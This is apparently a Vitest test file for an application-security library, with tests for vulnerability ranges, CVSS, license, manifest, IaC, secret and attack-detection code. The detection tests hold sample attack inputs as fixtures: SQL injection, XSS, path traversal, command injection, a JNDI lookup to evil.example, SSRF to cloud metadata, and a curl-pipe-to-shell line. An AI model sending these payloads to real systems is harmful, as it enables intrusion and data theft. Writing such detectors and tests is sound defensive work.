// Application security building blocks without a database: version ranges, CVSS, licenses, manifest and
// OpenAPI parsing, attack rules, IaC and secret scanners, IP handling and the telemetry adapters.
import { deflateRawSync } from 'node:zlib';
import { describe, expect, it } from 'vitest';
import { cvss2Score, cvss3Score, osvSeverity, severityFromScore } from '../src/security/appsec/cvss';
import { denylistValue } from '../src/security/appsec/denylist';
import { pickCaseProject } from '../src/security/appsec/findings';
import { detectIacFormat, scanDockerfile, scanKubernetes, scanTerraformPlan } from '../src/security/appsec/iac';
import { clientIp, isPrivateIp, normalizeCidr, normalizeIp } from '../src/security/appsec/ip';
import { DEFAULT_LICENSE_DENY, evaluateLicense, licenseCategory, licenseMatches, normalizeLicense } from '../src/security/appsec/licenses';
import { canonicalPath, indexOperations, matchOperation, parseOpenApi } from '../src/security/appsec/openapi';
import { osvRecordToRow, parseOsvDump, readZip } from '../src/security/appsec/osv';
import { parseManifest, parsePurl } from '../src/security/appsec/parsers';
import { BehaviorTracker, deobfuscateJndi, detectPayloads, isLoginRequest, loginOutcome, type HttpSample } from '../src/security/appsec/rules';
import { declaredDependencies, logHttpSample, parseDependencyEntry, scopePackage, spanHttpSample, splitTarget, stackPackages } from '../src/security/appsec/scanner';
import { redact, scanSecrets, secretFingerprint } from '../src/security/appsec/secrets';
import { comparePep440, compareSemver, describeRanges, fixedVersionFor, isAffected, normalizeName, normalizeVersion } from '../src/security/appsec/versions';

describe('versions and OSV ranges', () => {
  const lodash = { ranges: [{ type: 'SEMVER', events: [{ introduced: '0' }, { fixed: '4.17.21' }] }] };
  const twoRanges = { ranges: [{ type: 'ECOSYSTEM', events: [{ introduced: '2.0.0' }, { fixed: '2.3.1' }, { introduced: '3.0.0' }, { last_affected: '3.1.0' }] }] };

  it('evaluates introduced, fixed and last_affected events', () => {
    expect(isAffected('npm', '4.17.20', lodash)).toBe(true);
    expect(isAffected('npm', '4.17.21', lodash)).toBe(false);
    expect(isAffected('npm', '5.0.0', lodash)).toBe(false);
    expect(['1.9.9', '2.0.0', '2.3.0', '2.3.1', '3.0.0', '3.1.0', '3.1.1'].map((v) => isAffected('npm', v, twoRanges))).toEqual([false, true, true, false, true, true, false]);
    expect(isAffected('npm', '1.2.3', { versions: ['1.2.3'] })).toBe(true);
  });

  it('picks the nearest fix and describes ranges', () => {
    expect(fixedVersionFor('npm', '2.1.0', twoRanges)).toBe('2.3.1');
    expect(fixedVersionFor('npm', '3.0.5', twoRanges)).toBeNull();
    expect(fixedVersionFor('npm', '4.17.15', lodash)).toBe('4.17.21');
    expect(describeRanges(lodash)).toEqual(['< 4.17.21']);
    expect(describeRanges(twoRanges)).toEqual(['>= 2.0.0, < 2.3.1', '>= 3.0.0, <= 3.1.0']);
    expect(describeRanges({ ranges: [{ type: 'ECOSYSTEM', events: [{ introduced: '0' }] }] })).toEqual(['all versions']);
  });

  it('orders versions per ecosystem', () => {
    expect(compareSemver('1.0.0-rc.1', '1.0.0')).toBeLessThan(0);
    expect(compareSemver('v1.10.0', '1.9.9')).toBeGreaterThan(0);
    expect(comparePep440('1.0.dev1', '1.0a1')).toBeLessThan(0);
    expect(comparePep440('1.0rc1', '1.0')).toBeLessThan(0);
    expect(comparePep440('1.0.post1', '1.0')).toBeGreaterThan(0);
    expect(comparePep440('1.0', '1.0.0')).toBe(0);
    expect(isAffected('PyPI', '2.31.0', { ranges: [{ type: 'ECOSYSTEM', events: [{ introduced: '0' }, { fixed: '2.32.0' }] }] })).toBe(true);
    expect(normalizeName('PyPI', 'Python_Dateutil')).toBe('python-dateutil');
    expect(normalizeName('npm', 'Lodash')).toBe('lodash');
    expect(normalizeVersion('Go', 'v1.2.3+incompatible')).toBe('1.2.3');
  });
});

describe('CVSS and OSV severity', () => {
  it('scores v3 and v2 vectors', () => {
    expect(cvss3Score('CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H')).toBe(9.8);
    expect(cvss3Score('CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N')).toBe(6.1);
    expect(cvss2Score('AV:N/AC:L/Au:N/C:P/I:P/A:P')).toBe(7.5);
    expect(cvss3Score('not a vector')).toBeNull();
    expect([9.8, 7, 4, 0.1].map((s) => severityFromScore(s))).toEqual(['critical', 'high', 'medium', 'low']);
  });

  it('prefers CVSS v3, then the database label, then estimates', () => {
    expect(osvSeverity({ severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H' }], database_specific: { severity: 'LOW' } })).toEqual({
      severity: 'critical',
      score: 9.8,
      vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
    });
    expect(osvSeverity({ database_specific: { severity: 'MODERATE' } }).severity).toBe('medium');
    expect(osvSeverity({ affected: [{ ecosystem_specific: { severity: 'HIGH' } }] }).severity).toBe('high');
    expect(osvSeverity({ severity: [{ type: 'CVSS_V2', score: 'AV:N/AC:L/Au:N/C:P/I:P/A:P' }] })).toMatchObject({ severity: 'high', score: 7.5 });
    expect(osvSeverity({}).severity).toBe('unknown');
  });

  it('converts OSV records to rows', () => {
    expect(osvRecordToRow({ summary: 'no id' }, 'import')).toBeNull();
    const row = osvRecordToRow(
      { id: 'GHSA-xxxx', aliases: ['CVE-2020-1'], details: 'First line\nmore', affected: [{ package: { ecosystem: 'npm', name: 'x' }, ranges: [{ type: 'SEMVER', events: [{ introduced: '0' }] }] }], references: [{ type: 'WEB', url: 'javascript:alert(1)' }, { url: 'https://example.com/a' }] },
      'import',
    );
    expect(row).toMatchObject({ id: 'GHSA-xxxx', aliases: ['CVE-2020-1'], summary: 'First line', severity: 'unknown', source: 'import', references: [{ type: 'WEB', url: 'https://example.com/a' }] });
  });
});

describe('licenses', () => {
  it('normalizes free-form license text to SPDX', () => {
    expect(normalizeLicense('MIT License')).toBe('MIT');
    expect(normalizeLicense('MIT/Apache-2.0')).toBe('MIT OR Apache-2.0');
    expect(normalizeLicense(['MIT', 'ISC'])).toBe('MIT OR ISC');
    expect(normalizeLicense('GPL-3.0')).toBe('GPL-3.0-only');
    expect(normalizeLicense('Apache 2.0')).toBe('Apache-2.0');
    expect(normalizeLicense('UNLICENSED')).toBe('LicenseRef-Proprietary');
    expect(normalizeLicense('NOASSERTION')).toBe('');
  });

  it('evaluates OR and AND expressions against the deny list', () => {
    expect(evaluateLicense('MIT OR GPL-3.0-only', DEFAULT_LICENSE_DENY)).toEqual({ violation: false, denied: [] });
    expect(evaluateLicense('MIT AND GPL-3.0-only', DEFAULT_LICENSE_DENY)).toEqual({ violation: true, denied: ['GPL-3.0-only'] });
    expect(evaluateLicense('AGPL-3.0-only', DEFAULT_LICENSE_DENY).violation).toBe(true);
    expect(evaluateLicense('LGPL-2.1-only', DEFAULT_LICENSE_DENY).violation).toBe(false);
    expect(evaluateLicense('GPL-3.0-only', [])).toEqual({ violation: false, denied: [] });
    expect(licenseMatches('GPL-3.0-only', 'GPL-*')).toBe(true);
    expect(licenseMatches('LGPL-3.0-only', 'GPL-*')).toBe(false);
  });

  it('categorizes licenses', () => {
    expect(licenseCategory('MIT')).toBe('permissive');
    expect(licenseCategory('LGPL-2.1-only')).toBe('weak_copyleft');
    expect(licenseCategory('GPL-3.0-only')).toBe('strong_copyleft');
    expect(licenseCategory('AGPL-3.0-only')).toBe('network_copyleft');
    expect(licenseCategory('MIT OR GPL-3.0-only')).toBe('permissive');
    expect(licenseCategory('MIT AND GPL-3.0-only')).toBe('strong_copyleft');
    expect(licenseCategory('')).toBe('unknown');
  });
});

describe('manifest parsing', () => {
  it('reads package-lock v3 with direct and dev flags', () => {
    const lock = JSON.stringify({
      name: 'checkout',
      lockfileVersion: 3,
      packages: {
        '': { name: 'checkout', version: '1.0.0', dependencies: { lodash: '^4.17.20', express: '^4.18.2' }, devDependencies: { vitest: '^1.0.0' } },
        'node_modules/lodash': { version: '4.17.20', license: 'MIT' },
        'node_modules/express': { version: '4.18.2', license: 'MIT' },
        'node_modules/express/node_modules/debug': { version: '2.6.9' },
        'node_modules/vitest': { version: '1.0.0', dev: true },
        'node_modules/local-lib': { resolved: '../lib', link: true },
      },
    });
    const m = parseManifest(lock, 'package-lock.json');
    expect(m).toMatchObject({ format: 'package-lock', name: 'checkout', warnings: [] });
    expect(m.packages.map((p) => [p.name, p.version, p.direct, p.dev])).toEqual([
      ['debug', '2.6.9', false, false],
      ['express', '4.18.2', true, false],
      ['lodash', '4.17.20', true, false],
      ['vitest', '1.0.0', true, true],
    ]);
    expect(m.packages[2]).toMatchObject({ ecosystem: 'npm', purl: 'pkg:npm/lodash@4.17.20', license: 'MIT' });
  });

  it('reads requirements.txt and warns about unpinned lines', () => {
    const m = parseManifest('Django==4.2.0\nrequests>=2.0\n# comment\nflask[async]==2.3.2 ; python_version > "3.8"\n-r base.txt\n', 'requirements.txt');
    expect(m.format).toBe('requirements');
    expect(m.packages.map((p) => `${p.ecosystem}:${p.name}@${p.version}`)).toEqual(['PyPI:django@4.2.0', 'PyPI:flask@2.3.2']);
    expect(m.warnings).toEqual([expect.stringContaining('1 requirement(s) are not pinned')]);
  });

  it('keeps the highest version of each module in go.sum', () => {
    const sum = ['github.com/gin-gonic/gin v1.9.0 h1:abc=', 'github.com/gin-gonic/gin v1.9.0/go.mod h1:def=', 'github.com/gin-gonic/gin v1.9.1 h1:ghi=', 'golang.org/x/net v0.17.0+incompatible h1:jkl='].join('\n');
    const m = parseManifest(sum, 'go.sum');
    expect(m.packages.map((p) => `${p.name}@${p.version}`)).toEqual(['github.com/gin-gonic/gin@1.9.1', 'golang.org/x/net@0.17.0']);
    expect(m.warnings[0]).toMatch(/go\.sum lists every module version/);
  });

  it('reads CycloneDX with its dependency graph', () => {
    const doc = {
      bomFormat: 'CycloneDX',
      specVersion: '1.5',
      metadata: { component: { 'bom-ref': 'app', name: 'payments', type: 'application' } },
      components: [
        { 'bom-ref': 'django', name: 'Django', version: '4.2.0', purl: 'pkg:pypi/django@4.2.0', licenses: [{ license: { id: 'BSD-3-Clause' } }] },
        { 'bom-ref': 'sqlparse', name: 'sqlparse', version: '0.4.3', purl: 'pkg:pypi/sqlparse@0.4.3' },
        { 'bom-ref': 'pytest', name: 'pytest', version: '7.0.0', purl: 'pkg:pypi/pytest@7.0.0', scope: 'excluded' },
      ],
      dependencies: [
        { ref: 'app', dependsOn: ['django', 'pytest'] },
        { ref: 'django', dependsOn: ['sqlparse'] },
      ],
    };
    const m = parseManifest(JSON.stringify(doc));
    expect(m).toMatchObject({ format: 'cyclonedx-json', formatVersion: '1.5', name: 'payments', warnings: [] });
    expect(m.packages.map((p) => [p.ecosystem, p.name, p.version, p.direct, p.dev, p.license])).toEqual([
      ['PyPI', 'django', '4.2.0', true, false, 'BSD-3-Clause'],
      ['PyPI', 'pytest', '7.0.0', true, true, ''],
      ['PyPI', 'sqlparse', '0.4.3', false, false, ''],
    ]);
    const flat = parseManifest(JSON.stringify({ ...doc, dependencies: [] }));
    expect(flat.warnings).toEqual([expect.stringMatching(/no dependency graph/)]);
  });

  it('parses purls and rejects unknown input', () => {
    expect(parsePurl('pkg:npm/%40scope/name@1.0.0')).toMatchObject({ type: 'npm', namespace: '@scope', name: 'name', version: '1.0.0' });
    expect(() => parseManifest('hello world')).toThrow(/Unrecognized manifest/);
    expect(() => parseManifest('{"lockfileVersion": 3, "packages": ', 'package-lock.json')).toThrow(/Could not parse/);
  });
});

describe('OpenAPI', () => {
  const spec = parseOpenApi(`openapi: 3.0.3
info: { title: Checkout API, version: 2.1.0 }
servers: [{ url: 'https://api.example.com/v1' }]
security: [{ bearer: [] }]
paths:
  /orders/{orderId}:
    get: { operationId: getOrder, summary: Fetch an order }
    delete: { deprecated: true }
  /health:
    get: { security: [] }
`);

  it('reads operations with security and deprecation', () => {
    expect(spec).toMatchObject({ title: 'Checkout API', version: '2.1.0', format: 'openapi-3', basePath: '/v1' });
    expect(spec.operations).toEqual([
      { method: 'GET', path: '/orders/{orderId}', operationId: 'getOrder', summary: 'Fetch an order', deprecated: false, secured: true },
      { method: 'DELETE', path: '/orders/{orderId}', deprecated: true, secured: true },
      { method: 'GET', path: '/health', deprecated: false, secured: false },
    ]);
    const swagger = parseOpenApi(JSON.stringify({ swagger: '2.0', basePath: '/api/', paths: { '/pets': { get: {} } } }));
    expect(swagger).toMatchObject({ format: 'swagger-2', basePath: '/api', operations: [{ method: 'GET', path: '/pets' }] });
    expect(() => parseOpenApi('{"hello": 1}')).toThrow(/not an OpenAPI 3 or Swagger 2/);
    expect(() => parseOpenApi('openapi: 3.0.0\npaths: {}')).toThrow(/no operations/);
  });

  it('matches traced routes with or without the base path', () => {
    expect(canonicalPath('/Users/{id}/')).toBe('/users/{}');
    expect(canonicalPath('/orders/:orderId')).toBe('/orders/{}');
    const index = indexOperations(spec);
    expect(matchOperation(index, 'get', '/v1/orders/:id')?.operationId).toBe('getOrder');
    expect(matchOperation(index, 'GET', '/orders/{order_id}')?.operationId).toBe('getOrder');
    expect(matchOperation(index, 'POST', '/orders/{id}')).toBeNull();
  });
});

describe('attack payload rules', () => {
  const detect = (p: Partial<Pick<HttpSample, 'path' | 'query' | 'userAgent' | 'headers' | 'body' | 'status'>>) =>
    detectPayloads({ path: '/', query: null, userAgent: null, headers: {}, body: null, status: 200, ...p }).map((m) => [m.rule, m.severity, m.location]);

  it('detects injections in parameters, bodies and headers', () => {
    expect(detect({ query: `id=${encodeURIComponent("1' OR '1'='1")}` })).toEqual([['sqli', 'high', 'query:id']]);
    expect(detect({ query: 'q=1%20UNION%20SELECT%20password%20FROM%20users' })).toEqual([['sqli', 'high', 'query:q']]);
    expect(detect({ body: JSON.stringify({ comment: '<script>alert(1)</script>' }) })).toEqual([['xss', 'medium', 'body:comment']]);
    expect(detect({ query: 'file=..%2F..%2F..%2Fetc%2Fpasswd' })).toEqual([['lfi', 'high', 'query:file']]);
    expect(detect({ body: 'host=8.8.8.8;whoami' })).toEqual([['cmdi', 'high', 'body:host']]);
    expect(detect({ query: `name=${encodeURIComponent('{{7*7}}')}` })).toEqual([['ssti', 'high', 'query:name']]);
    expect(detect({ headers: { 'x-api-version': '${${lower:j}ndi:ldap://evil.example/a}' } })).toEqual([['jndi', 'critical', 'header:x-api-version']]);
  });

  it('grades SSRF targets, scanners and sensitive file probes', () => {
    expect(detect({ query: 'url=http://169.254.169.254/latest/meta-data/' })).toEqual([['ssrf', 'critical', 'query:url']]);
    expect(detect({ query: 'url=http://10.0.0.5/admin' })).toEqual([['ssrf', 'medium', 'query:url']]);
    expect(detect({ query: 'url=gopher://evil.example:25/' })).toEqual([['ssrf', 'high', 'query:url']]);
    expect(detect({ query: 'url=https://example.com/a' })).toEqual([]);
    expect(detect({ userAgent: 'sqlmap/1.7.2#stable (https://sqlmap.org)' })).toEqual([['scanner', 'medium', 'header:user-agent']]);
    expect(detect({ userAgent: 'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)' })).toEqual([['scanner', 'low', 'header:user-agent']]);
    expect(detect({ path: '/.env', status: 404 })).toEqual([['recon', 'low', 'path']]);
    expect(detect({ path: '/.git/config', status: 200 })).toEqual([['recon', 'medium', 'path']]);
  });

  it('leaves ordinary traffic alone', () => {
    expect(detect({ path: '/api/orders/42', query: "page=2&sort=desc&name=O'Brien", userAgent: 'Mozilla/5.0 (Macintosh)', body: JSON.stringify({ email: 'ada@example.com', qty: 2 }) })).toEqual([]);
  });

  it('folds obfuscated JNDI lookups', () => {
    expect(deobfuscateJndi('${${lower:j}${::-n}di:ldap://x.example/a}')).toBe('${jndi:ldap://x.example/a}');
  });
});

describe('login detection', () => {
  it('recognizes login requests and outcomes', () => {
    expect(isLoginRequest('POST', '/api/login', null)).toBe(true);
    expect(isLoginRequest('POST', '/users/sign_in', null)).toBe(true);
    expect(isLoginRequest('POST', '/x', '/oauth/token')).toBe(true);
    expect(isLoginRequest('GET', '/login', null)).toBe(false);
    expect(isLoginRequest('POST', '/api/orders', null)).toBe(false);
    expect([401, 403, 422, 200, 302, 500].map((s) => loginOutcome({}, s))).toEqual([false, false, false, true, true, null]);
    expect(loginOutcome({ success: 'true' }, 401)).toBe(true);
    expect(loginOutcome({ failure: true }, 200)).toBe(false);
    expect(loginOutcome({}, null)).toBeNull();
  });

  it('flags brute force, then account takeover, reporting each attempt once', () => {
    const t = new BehaviorTracker<number>({ windowMs: 10 * 60_000, bruteForceThreshold: 5, credentialStuffingUsers: 4 });
    const ip = '203.0.113.9';
    for (let i = 0; i < 4; i++) expect(t.observe(ip, { ts: 1000 * i, user: 'ada', success: false, ref: i })).toEqual([]);
    const bf = t.observe(ip, { ts: 4000, user: 'ada', success: false, ref: 4 });
    expect(bf).toHaveLength(1);
    expect(bf[0]).toMatchObject({ rule: 'brute_force', severity: 'high', ip, detail: '5 failed logins in 10 min' });
    expect(bf[0]!.attempts.map((a) => a.ref)).toEqual([0, 1, 2, 3, 4]);
    expect(t.observe(ip, { ts: 5000, user: 'ada', success: false, ref: 5 }).map((m) => [m.rule, m.attempts.map((a) => a.ref)])).toEqual([['brute_force', [5]]]);
    const ato = t.observe(ip, { ts: 6000, user: 'ada', success: true, ref: 6 });
    expect(ato.map((m) => [m.rule, m.severity, m.attempts.map((a) => a.ref)])).toEqual([['account_takeover', 'critical', [6]]]);
    expect(ato[0]!.detail).toBe('login succeeded for ada after 6 failed attempts (6 for this account) from this address');
  });

  it('flags credential stuffing across accounts and forgets old attempts', () => {
    const t = new BehaviorTracker<string>({ windowMs: 60_000, bruteForceThreshold: 5, credentialStuffingUsers: 4 });
    const results = ['amy', 'bob', 'cat', 'dan'].map((user, i) => t.observe('198.51.100.4', { ts: i, user, success: false, ref: user }));
    expect(results.slice(0, 3).flat()).toEqual([]);
    expect(results[3]!.map((m) => [m.rule, m.attempts.length])).toEqual([['credential_stuffing', 4]]);
    t.observe('192.0.2.1', { ts: 0, user: null, success: false, ref: 'a' });
    t.observe('192.0.2.1', { ts: 1000, user: null, success: false, ref: 'b' });
    expect(t.observe('192.0.2.1', { ts: 120_000, user: null, success: false, ref: 'c' })).toEqual([]);
    expect(t.size).toBe(2);
    t.prune(500_000);
    expect(t.size).toBe(0);
  });
});

describe('IaC scanners', () => {
  it('checks Kubernetes workloads', () => {
    const yaml = `apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
spec:
  template:
    spec:
      containers:
        - name: app
          image: nginx:latest
          securityContext:
            privileged: true
          env:
            - name: DB_PASSWORD
              value: hunter2hunter2
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: api
  namespace: prod
spec:
  template:
    spec:
      securityContext:
        runAsNonRoot: true
      containers:
        - name: api
          image: registry.example.com/api@sha256:0123abcd
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
          resources:
            limits: { cpu: 500m, memory: 256Mi }
`;
    expect(detectIacFormat(yaml, 'deploy.yaml')).toBe('kubernetes');
    const issues = scanKubernetes(yaml);
    expect(issues.map((i) => i.rule)).toEqual(['K8S-PRIVILEGED', 'K8S-RUN-AS-ROOT', 'K8S-NO-LIMITS', 'K8S-LATEST-TAG', 'K8S-WRITABLE-ROOT-FS', 'K8S-ENV-SECRET']);
    expect(new Set(issues.map((i) => i.resource))).toEqual(new Set(['Deployment/default/web']));
    expect(issues[0]).toMatchObject({ severity: 'critical', location: 'spec.template.spec.containers[0].securityContext.privileged' });
  });

  it('checks Terraform plans', () => {
    const plan = JSON.stringify({
      format_version: '1.2',
      planned_values: {
        root_module: {
          resources: [
            { address: 'aws_s3_bucket.logs', mode: 'managed', type: 'aws_s3_bucket', values: { acl: 'public-read-write' } },
            {
              address: 'aws_security_group.ssh',
              mode: 'managed',
              type: 'aws_security_group',
              values: {
                ingress: [
                  { from_port: 22, to_port: 22, protocol: 'tcp', cidr_blocks: ['0.0.0.0/0'] },
                  { from_port: 443, to_port: 443, protocol: 'tcp', cidr_blocks: ['0.0.0.0/0'] },
                ],
              },
            },
            { address: 'aws_db_instance.main', mode: 'managed', type: 'aws_db_instance', values: { publicly_accessible: true, storage_encrypted: true } },
            { address: 'aws_iam_policy.admin', mode: 'managed', type: 'aws_iam_policy', values: { policy: JSON.stringify({ Statement: [{ Effect: 'Allow', Action: '*', Resource: '*' }] }) } },
          ],
        },
      },
    });
    expect(detectIacFormat(plan, 'plan.json')).toBe('terraform-plan');
    const issues = scanTerraformPlan(plan);
    expect(issues.map((i) => [i.rule, i.resource, i.severity])).toEqual([
      ['TF-S3-PUBLIC-ACL', 'aws_s3_bucket.logs', 'critical'],
      ['TF-SG-OPEN', 'aws_security_group.ssh', 'high'],
      ['TF-DB-PUBLIC', 'aws_db_instance.main', 'high'],
      ['TF-IAM-WILDCARD', 'aws_iam_policy.admin', 'high'],
    ]);
    expect(issues[1]).toMatchObject({ location: 'ingress[0]', message: 'aws_security_group.ssh allows port 22 from 0.0.0.0/0.' });
    expect(() => scanTerraformPlan('{nope')).toThrow(/invalid Terraform plan JSON/);
  });

  it('checks Dockerfiles', () => {
    const risky = 'FROM node:latest\nENV API_TOKEN=abc123secret\nADD https://example.com/tool.tar.gz /opt/\nRUN curl -fsSL https://get.example.com/install.sh | sh\nCMD ["node", "server.js"]\n';
    expect(detectIacFormat(risky, 'Dockerfile')).toBe('dockerfile');
    expect(scanDockerfile(risky).map((i) => [i.rule, i.location])).toEqual([
      ['DF-LATEST-TAG', 'line 1'],
      ['DF-SECRET-ENV', 'line 2'],
      ['DF-ADD-URL', 'line 3'],
      ['DF-CURL-PIPE-SHELL', 'line 4'],
      ['DF-ROOT-USER', 'line 1'],
    ]);
    const hardened = 'FROM node:20.11-alpine AS build\nRUN npm ci\nFROM gcr.io/distroless/nodejs20-debian12@sha256:abcd\nCOPY --from=build /app /app\nUSER nonroot\n';
    expect(scanDockerfile(hardened)).toEqual([]);
    expect(() => scanDockerfile('RUN echo hi')).toThrow(/no FROM/);
  });
});

describe('secret scanner', () => {
  it('finds, redacts and deduplicates secrets, skipping examples and placeholders', () => {
    const githubToken = `ghp_${'a1B2c3D4e5'.repeat(4)}`;
    const text = [
      'aws_access_key_id = AKIAZ7Q3K5M2N8P4R6T1',
      'example = AKIAIOSFODNN7EXAMPLE',
      `token: ${githubToken}`,
      'password = "your_password_here"',
      'api_key = "Zx8#kq2!Lm9@Vb4$Tn"',
      'again = AKIAZ7Q3K5M2N8P4R6T1',
    ].join('\n');
    const issues = scanSecrets(text, 'config/app.env');
    expect(issues.map((i) => [i.rule, i.line, i.severity])).toEqual([
      ['aws-access-key-id', 1, 'high'],
      ['github-token', 3, 'critical'],
      ['generic-secret', 5, 'medium'],
    ]);
    expect(issues[0]).toMatchObject({ resource: 'config/app.env', location: 'line 1', preview: 'AKIA••••••••', fingerprint: secretFingerprint('aws-access-key-id', 'AKIAZ7Q3K5M2N8P4R6T1') });
    expect(issues[1]!.preview).toBe('ghp_a1••••••••');
    const serialized = JSON.stringify(issues);
    for (const secret of ['Z7Q3K5M2N8P4R6T1', githubToken, 'Zx8#kq2!Lm9@Vb4$Tn']) expect(serialized).not.toContain(secret);
    expect(redact('short-secret')).toBe('shor••••••••');
    expect(redact('abc')).toBe('ab••••••••');
  });
});

describe('IP addresses and the denylist', () => {
  it('normalizes addresses and CIDR blocks', () => {
    expect(normalizeIp('::ffff:10.0.0.1')).toBe('10.0.0.1');
    expect(normalizeIp('2001:DB8:0:0:0:0:0:1')).toBe('2001:db8::1');
    expect(normalizeIp('nope')).toBeNull();
    expect(normalizeCidr('203.0.113.7/32')).toBe('203.0.113.7');
    expect(normalizeCidr('10.1.2.3/8')).toBe('10.0.0.0/8');
    expect(['10.2.3.4', '172.20.0.1', '192.168.1.1', '100.64.0.1', '127.0.0.1', '::1', 'fd12::1', '203.0.113.7', '8.8.8.8'].map(isPrivateIp)).toEqual([
      true,
      true,
      true,
      true,
      true,
      true,
      true,
      false,
      false,
    ]);
  });

  it('picks the client address from X-Forwarded-For', () => {
    expect(clientIp(['10.0.0.2:5555'], '10.0.0.9, 198.51.100.23:443')).toBe('198.51.100.23');
    expect(clientIp(['10.0.0.2:5555'], '10.0.0.9')).toBe('10.0.0.9');
    expect(clientIp(['10.0.0.2:5555'])).toBe('10.0.0.2');
    expect(clientIp(['[2001:db8::1]:443'])).toBe('2001:db8::1');
    expect(clientIp([null, 'garbage'])).toBeNull();
  });

  it('refuses denylist entries wider than a /8', () => {
    expect(denylistValue(' 203.0.113.7/32 ')).toBe('203.0.113.7');
    expect(denylistValue('198.51.100.0/24')).toBe('198.51.100.0/24');
    expect(() => denylistValue('10.0.0.0/7')).toThrow(/refusing to block more than a \/8/);
    expect(() => denylistValue('2001:db8::/16')).toThrow(/\/32/);
    expect(() => denylistValue('not-an-ip')).toThrow(/not an IP address/);
  });
});

describe('OSV dumps', () => {
  /** A zip archive built by hand: stored or deflated entries, as in OSV's all.zip exports. */
  function zip(entries: Array<{ name: string; data: string; deflate?: boolean }>): Buffer {
    const parts: Buffer[] = [];
    const central: Buffer[] = [];
    let offset = 0;
    for (const e of entries) {
      const raw = Buffer.from(e.data);
      const body = e.deflate ? deflateRawSync(raw) : raw;
      const name = Buffer.from(e.name);
      const local = Buffer.alloc(30);
      local.writeUInt32LE(0x04034b50, 0);
      local.writeUInt16LE(e.deflate ? 8 : 0, 8);
      local.writeUInt32LE(body.length, 18);
      local.writeUInt32LE(raw.length, 22);
      local.writeUInt16LE(name.length, 26);
      const dir = Buffer.alloc(46);
      dir.writeUInt32LE(0x02014b50, 0);
      dir.writeUInt16LE(e.deflate ? 8 : 0, 10);
      dir.writeUInt32LE(body.length, 20);
      dir.writeUInt32LE(raw.length, 24);
      dir.writeUInt16LE(name.length, 28);
      dir.writeUInt32LE(offset, 42);
      parts.push(local, name, body);
      central.push(dir, name);
      offset += 30 + name.length + body.length;
    }
    const cd = Buffer.concat(central);
    const end = Buffer.alloc(22);
    end.writeUInt32LE(0x06054b50, 0);
    end.writeUInt16LE(entries.length, 8);
    end.writeUInt16LE(entries.length, 10);
    end.writeUInt32LE(cd.length, 12);
    end.writeUInt32LE(offset, 16);
    return Buffer.concat([...parts, cd, end]);
  }

  it('reads zip archives with stored and deflated entries', () => {
    const archive = zip([
      { name: 'npm/', data: '' },
      { name: 'GHSA-1.json', data: JSON.stringify({ id: 'GHSA-1' }) },
      { name: 'GHSA-2.json', data: JSON.stringify({ id: 'GHSA-2', summary: 'x'.repeat(500) }), deflate: true },
      { name: 'README.txt', data: 'not a record' },
    ]);
    expect(readZip(archive).map((f) => f.name)).toEqual(['GHSA-1.json', 'GHSA-2.json', 'README.txt']);
    expect(parseOsvDump(archive)).toEqual([{ id: 'GHSA-1' }, { id: 'GHSA-2', summary: 'x'.repeat(500) }]);
    expect(() => readZip(Buffer.from('plain text, not a zip archive'))).toThrow(/not a zip archive/);
  });

  it('reads JSON arrays, {vulns} documents, single records and JSON lines', () => {
    expect(parseOsvDump('[{"id":"A"},{"id":"B"}]')).toEqual([{ id: 'A' }, { id: 'B' }]);
    expect(parseOsvDump('{"vulns":[{"id":"A"}]}')).toEqual([{ id: 'A' }]);
    expect(parseOsvDump('{"id":"A"}')).toEqual([{ id: 'A' }]);
    expect(parseOsvDump('{"id":"A"}\n\n{"id":"B"}\n')).toEqual([{ id: 'A' }, { id: 'B' }]);
    expect(parseOsvDump('')).toEqual([]);
    expect(() => parseOsvDump('{"id":"A"}\n{oops')).toThrow(/line 2 is not valid JSON/);
  });
});

describe('telemetry adapters', () => {
  it('splits request targets', () => {
    expect(splitTarget('https://shop.example/p/q?x=1#frag')).toEqual({ path: '/p/q', query: 'x=1' });
    expect(splitTarget('https://shop.example')).toEqual({ path: '/', query: null });
    expect(splitTarget('/only')).toEqual({ path: '/only', query: null });
    expect(splitTarget(null)).toEqual({ path: null, query: null });
  });

  it('reads HTTP requests from server spans', () => {
    const sample = spanHttpSample(
      {
        resource: 'POST /api/login',
        kind: 'server',
        is_entry: true,
        http_status: 401,
        attributes: {
          'http.request.method': 'POST',
          'http.route': '/api/login',
          'url.full': 'https://shop.example/api/login?next=%2Fcart',
          'client.address': '10.0.0.7',
          'http.request.header.x-forwarded-for': ['203.0.113.50, 10.0.0.7'],
          'user_agent.original': 'curl/8.4.0',
          'opsvorn.login.user': 'ada@example.com',
        },
      },
      1000,
    );
    expect(sample).toMatchObject({
      route: '/api/login',
      explicitRoute: true,
      headersCaptured: true,
      sample: { ts: 1000, ip: '203.0.113.50', method: 'POST', path: '/api/login', query: 'next=%2Fcart', status: 401, userAgent: 'curl/8.4.0', login: { user: 'ada@example.com', success: false } },
    });
    expect(spanHttpSample({ resource: 'GET /x', kind: 'internal', is_entry: false, http_status: null, attributes: {} }, 0)).toBeNull();
    expect(spanHttpSample({ resource: 'GET /health', kind: 'server', is_entry: true, http_status: 200, attributes: null }, 0)).toMatchObject({ route: '/health', explicitRoute: false, headersCaptured: false });
  });

  it('reads HTTP requests from access logs', () => {
    const combined = logHttpSample({ message: '203.0.113.9 - - [10/Oct/2026:13:55:36 +0000] "POST /login HTTP/1.1" 401 512 "-" "python-requests/2.31"', attributes: {} }, 5);
    expect(combined).toMatchObject({ ts: 5, ip: '203.0.113.9', method: 'POST', path: '/login', query: null, status: 401, userAgent: 'python-requests/2.31', headers: {}, login: { user: null, success: false } });
    const structured = logHttpSample({ message: 'request served', attributes: { 'http.method': 'get', 'http.url': '/search?q=1', 'http.status_code': 200, 'network.client.ip': '198.51.100.7' } }, 6);
    expect(structured).toMatchObject({ ip: '198.51.100.7', method: 'GET', path: '/search', query: 'q=1', status: 200, login: null });
    expect(logHttpSample({ message: 'cache warmed', attributes: {} }, 0)).toBeNull();
  });

  it('maps instrumentation scopes to libraries', () => {
